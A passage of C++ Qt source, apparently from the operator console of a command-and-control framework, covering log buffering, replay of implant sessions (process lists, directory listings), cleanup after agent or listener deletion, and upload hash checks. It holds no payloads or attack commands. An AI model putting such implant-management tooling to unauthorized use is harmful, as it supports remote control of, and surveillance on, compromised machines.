    if (message.contains(QLatin1String("HTTP 401")) ||
        message.contains(QLatin1String("HTTP 403"))) {
        m_restError = true;
        updateConnLabel();
    }
}

// One client-side Event log row (saves, upload validation failures): the
// persistent record the console-only lines were missing (audit §6.9).
// The console buffer on screen is NOT a safe home for these — with an
// implant selected, the general log is hidden behind it — so the event
// log (its own tab, always reachable) carries the lasting trace.
void MainWindow::recordClientEvent(const QString &label,
                                   const QString &details, bool bad)
{
    appendEventLog(QDateTime::currentDateTime().toString(QStringLiteral("HH:mm:ss")),
                   QStringLiteral("system"), label, QString(), details, bad);
}

void MainWindow::appendConsole(const QString &line, int level)
{
    const QString stamp = QDateTime::currentDateTime().toString(QStringLiteral("HH:mm:ss"));
    m_generalLog.append({level, stamp + QStringLiteral("  ") + line});
    while (m_generalLog.size() > kConsoleBufferLines) {
        m_generalLog.removeFirst();
    }
    // General events are only visible while no implant is selected. When
    // they ARE the buffer on screen, append incrementally instead of a
    // full-document rebuild (audit §6.11: the rebuild-per-append was
    // O(n) per line over a 2000-line buffer).
    if (m_selectedAgentId.isEmpty()) {
        appendConsoleLineVisible(level, line, stamp);
    }
}

void MainWindow::appendAgentLog(const QString &agentId, const QString &line, int level)
{
    const QString stamp = QDateTime::currentDateTime().toString(QStringLiteral("HH:mm:ss"));
    appendAgentLogAt(agentId, stamp, line, level);
}

// Appends one line with an explicit display timestamp (session replay: the
// record's own timestamp, not "now"). Same buffer/cap/render rules.
void MainWindow::appendAgentLogAt(const QString &agentId, const QString &stamp,
                                  const QString &line, int level)
{
    if (agentId.isEmpty()) {
        appendConsole(line, level);
        return;
    }
    QList<LogEntry> &buffer = m_agentLogs[agentId];
    buffer.append({level, stamp + QStringLiteral("  ") + line});
    while (buffer.size() > kConsoleBufferLines) {
        buffer.removeFirst();
    }
    // Only re-render when this implant's log is the one on screen — and
    // incrementally when it is (audit §6.11), with the same tail-follow
    // and level-filter rules as renderConsole().
    if (agentId == m_selectedAgentId) {
        appendConsoleLineVisible(level, line, stamp);
    }
}

// Incremental console append for the buffer currently on screen: the
// line goes straight into the widget (with renderConsole's scroll and
// level rules), skipping the full-document rebuild. A level that the
// current filter hides appends nothing and needs no rebuild.
void MainWindow::appendConsoleLineVisible(int level, const QString &line,
                                          const QString &stamp)
{
    if (level < m_logLevel) {
        return; // filtered out: the buffer holds it, the widget does not
    }
    QScrollBar *bar = m_console->verticalScrollBar();
    const int offset = bar->value();
    const bool followTail = bar->maximum() - bar->value() <= 4;
    m_console->appendPlainText(stamp + QStringLiteral("  ") + line);
    if (followTail) {
        bar->setValue(bar->maximum());
    } else {
        bar->setValue(offset);
    }
}

// Rebuilds an implant's session view from the server's persistent session
// record (fetched once per implant per client run — see onAgentRowChanged):
// the console transcript, the newest ps snapshot, every directory listing
// (oldest first, so newer data wins on collisions) and the working
// directory. Everything routes into the per-agent caches, so a background
// implant's record lands there and shows up when it is selected.
void MainWindow::onAgentSession(const QString &agentId, const QJsonObject &session)
{
    if (agentId.isEmpty() || session.isEmpty()) {
        return;
    }
    const bool selected = agentId == m_selectedAgentId;

    // Console transcript, oldest first. The record is the authoritative
    // transcript (the server persists the live lines as they happen), so
    // it REPLACES the buffer instead of appending after newer live lines
    // (audit §3.1: the old append could interleave history after live
    // output and duplicate a dispatch/result pair). Rendering is batched:
    // one rebuild at the end, not one full-document rebuild per replayed
    // line (the old path was O(n²) for up to 2000 entries).
    const QJsonArray console = session.value(QStringLiteral("console")).toArray();
    QList<LogEntry> replayed;
    replayed.reserve(static_cast<int>(console.size()));
    const QDateTime today = QDateTime::currentDateTime();
    for (const QJsonValue &value : console) {
        const QJsonObject entry = value.toObject();
        const QString text = entry.value(QStringLiteral("text")).toString();
        if (text.isEmpty()) {
            continue;
        }
        const int level = entry.value(QStringLiteral("level")).toInt(kLogInfo);
        // The record's timestamps replace "now" so the replayed log reads
        // like the original session. Qt::ISODate accepts both the
        // zero-fraction RFC3339 the server writes and fractional-second
        // variants (ISODateWithMs demanded ".zzz" and fell back to
        // "--:--:--" on the normal format — audit §6.6); the instant is
        // converted to LOCAL time (the server writes UTC) and carries
        // the date whenever the entry is not from today.
        QString stamp = QStringLiteral("--:--:--");
        const QDateTime when =
            QDateTime::fromString(entry.value(QStringLiteral("ts")).toString(),
                                  Qt::ISODate);
        if (when.isValid()) {
            const QDateTime local = when.toLocalTime();
            stamp = local.date() == today.date()
                        ? local.toString(QStringLiteral("HH:mm:ss"))
                        : local.toString(QStringLiteral("yyyy-MM-dd HH:mm:ss"));
        }
        replayed.append({level, stamp + QStringLiteral("  ") + text});
    }
    while (replayed.size() > kConsoleBufferLines) {
        replayed.removeFirst();
    }
    m_agentLogs[agentId] = replayed;

    // Working directory (cd tasks): restores the command prompt.
    const QString cwd = session.value(QStringLiteral("cwd")).toString();
    if (!cwd.isEmpty()) {
        m_agentCwd.insert(agentId, cwd);
        if (selected) {
            m_commandCwd = cwd;
            updateCommandPrompt();
        }
    }

    // Process tree: the newest `ps` snapshot (reconstruction takes the
    // newest process row; the older ones are history).
    const QString psText = session.value(QStringLiteral("process")).toObject()
                             .value(QStringLiteral("stdout"))
                             .toString();
    if (!psText.isEmpty()) {
        m_processTree->ingestPs(agentId, psText);
    }

    // File browser: every listing oldest first — each merge supersedes the
    // older data for the folders it covers (a folder listed twice ends up
    // with the newest listing).
    const QJsonArray listings = session.value(QStringLiteral("listings")).toArray();
    for (const QJsonValue &value : listings) {
        const QString listing =
            value.toObject().value(QStringLiteral("listing")).toString();
        if (!listing.isEmpty()) {
            m_filesBrowser->seedListing(agentId, listing);
        }
    }

    if (selected) {
        renderConsole(); // the ONE rebuild for the whole replay
    }
}

void MainWindow::renderConsole()
{
    // setPlainText() replaces the document and yanks the view back to the
    // top (the clear-and-reinsert collapses the scroll range, so even a
    // mid-log position gets clamped to 0). Remember where the reader was:
    // at the bottom (the tailing position) jump back to the newest line
    // after the swap; anywhere else restore the exact offset so reading
    // history is not interrupted by the next update.
    QScrollBar *bar = m_console->verticalScrollBar();
    const int offset = bar->value();
    const bool followTail = bar->maximum() - bar->value() <= 4;

    const QList<LogEntry> &source =
        m_selectedAgentId.isEmpty() ? m_generalLog : m_agentLogs.value(m_selectedAgentId);
    QStringList lines;
    lines.reserve(static_cast<int>(source.size()));
    for (const LogEntry &entry : source) {
        if (entry.level >= m_logLevel) {
            lines << entry.text;
        }
    }
    m_console->setPlainText(lines.join(QLatin1Char('\n')));

    if (followTail) {
        bar->setValue(bar->maximum());
    } else {
        bar->setValue(offset);
    }
}

// Agent-deletion cleanup shared by both notification paths (plan §4.1):
// the REST success callback and the ws agent_deleted handler. The
// originating client gets both notifications (the hub fans out to every
// socket, including the one whose REST call triggered the broadcast),
// so this runs twice by design — every step is idempotent and the
// second pass is a no-op. What each path SAYS stays with the caller:
// the REST confirmation is operator-facing (Info), the ws echo is
// redundant telemetry (Debug) — that level split is the existing
// dedupe for the console note, and the Event log row is written by the
// ws path alone (recordServerEvent), never here.
void MainWindow::cleanupAgentDeletion(const QString &agentId)
{
    const bool wasSelected = agentId == m_selectedAgentId;
    forgetAgent(agentId);
    if (wasSelected) {
        m_selectedAgentId.clear();
        m_graphView->setSelectedAgent(QString());
        populateTasksTable({});
        m_commandBar->setVisible(false);
        m_selectedAgentName.clear();
        m_selectedAgentJson = QJsonObject{};
        m_commandCwd.clear();
        renderConsole();
    }
    scheduleAgentRefresh();
}

// Listener-deletion cleanup shared by both notification paths (plan
// §4.1): the REST success callback and the ws listener_deleted handler.
// Drops the stale selection and refreshes the two lists whose records
// changed — the listeners feed loses the row, and the agents refresh
// covers the attribution the server nulled (ON DELETE SET NULL). Same
// level split and idempotence as cleanupAgentDeletion; the Event log
// row again comes from the ws path alone.
void MainWindow::cleanupListenerDeletion(const QString &listenerId)
{
    if (listenerId == m_selectedListenerId) {
        m_selectedListenerId.clear();
    }
    // Synchronous cache cleanup (audit §3.4): the cached row and the
    // table row go away NOW, so Edit/Toggle/Generate Payload/Delete
    // cannot keep operating on the deleted listener until the refresh
    // lands (or forever, if it fails), and a late list response has
    // nothing stale to resurrect in the cache.
    for (int i = m_listeners.size() - 1; i >= 0; --i) {
        if (m_listeners.at(i).toObject()
                .value(QStringLiteral("id"))
                .toString() == listenerId) {
            m_listeners.removeAt(i);
        }
    }
    for (int r = 0; r < m_listenersTable->rowCount(); ++r) {
        QTableWidgetItem *item = m_listenersTable->item(r, 0);
        if (item && item->data(Qt::UserRole).toString() == listenerId) {
            m_listenersTable->removeRow(r);
            break;
        }
    }
    updateStatusCounts();
    scheduleListenerRefresh();
    scheduleAgentRefresh(); // attribution nulled by ON DELETE SET NULL
}

// Synchronous artifact-row cleanup shared by the payload/BOF/.NET
// deletion handlers (audit §3.4): the cached record and the table's
// selection pointing at it go away NOW, so the row actions cannot keep
// operating on the deleted record until the scheduled refresh lands (or
// forever, if it fails).
void MainWindow::cleanupArtifactRow(QTableWidget *table, QJsonArray &cache,
                                    qint64 recordId)
{
    for (int i = cache.size() - 1; i >= 0; --i) {
        if (jsonId(cache.at(i).toObject().value(QStringLiteral("id"))) ==
            recordId) {
            cache.removeAt(i);
        }
    }
    if (table) {
        for (int r = 0; r < table->rowCount(); ++r) {
            QTableWidgetItem *item = table->item(r, 0);
            if (item &&
                item->data(Qt::UserRole).toString() == QString::number(recordId)) {
                table->removeRow(r);
                break;
            }
        }
        // The rows changed: the row-change tracker must not skip the
        // re-selection afterwards.
        m_lastRows.insert(table, -1);
    }
    updateStatusCounts();
}

// Compares a BOF/.NET upload confirmation's server-computed sha256
// against the local bytes' digest recorded at upload time (audit §5.3):
// a mismatch is a corrupt transfer and must not ride a success line.
void MainWindow::verifyUploadHash(const QString &what, const QString &name,
                                  const QString &serverSha256)
{
    auto it = m_uploadHashes.find(name);
    if (it == m_uploadHashes.end()) {
        return; // not an upload this client started (or already checked)
    }
    const QString local = it.value();
    m_uploadHashes.erase(it);
    if (!serverSha256.isEmpty() &&
        local.compare(serverSha256, Qt::CaseInsensitive) != 0) {
        appendConsole(QStringLiteral("%1 upload '%2': sha256 MISMATCH "
                                     "(local %3, server %4) — the stored "
                                     "bytes differ from the uploaded file")
                          .arg(what, name, local, serverSha256));
        recordClientEvent(QStringLiteral("upload"),
                          QStringLiteral("%1 '%2': sha256 mismatch")
                              .arg(what, name),
                          /*bad=*/true);
    }
}

// Drops every cached per-agent scrap for an implant that is gone: its
// console buffer, working directory, pending dispatch matches, and the
// Files/Processes/Screenshots/Downloads tabs' per-agent state.
void MainWindow::forgetAgent(const QString &agentId)
{
    m_agentLogs.remove(agentId);
    m_agentCwd.remove(agentId);
    m_rehydrated.remove(agentId);
    // Drop it from the cached rows too, so a listener-triggered
    // re-populate can't resurrect the deleted row before the next
    // agent refresh.
    for (int i = m_agents.size() - 1; i >= 0; --i) {
        if (m_agents.at(i).toObject()
                .value(QStringLiteral("id"))
                .toString() == agentId) {
            m_agents.removeAt(i);
        }
    }
    for (int i = m_consoleDispatches.size() - 1; i >= 0; --i) {
        if (m_consoleDispatches.at(i).agentId == agentId) {
            m_consoleDispatches.removeAt(i);
        }
    }
    m_filesBrowser->dropAgent(agentId);
    m_processTree->dropAgent(agentId);
    m_screenshotsViewer->dropAgent(agentId);
    m_downloadsViewer->dropAgent(agentId);
}

// Headless demo driver hook (plan §4.2): route through the single
// selection path (selectAgentRow — a no-op when the id matches no row)
// and then check that the current row actually carries the id, so the
// driver can tell "selected" from "not found" without duplicating the
// table's id scan.
bool MainWindow::selectAgentById(const QString &agentId)
{
    if (agentId.isEmpty()) {
        return false;
    }
    selectAgentRow(agentId);
    const int row = m_agentsTable->currentRow();
    const QTableWidgetItem *item =
        row >= 0 ? m_agentsTable->item(row, 0) : nullptr;
    return item && item->data(Qt::UserRole).toString() == agentId;
}
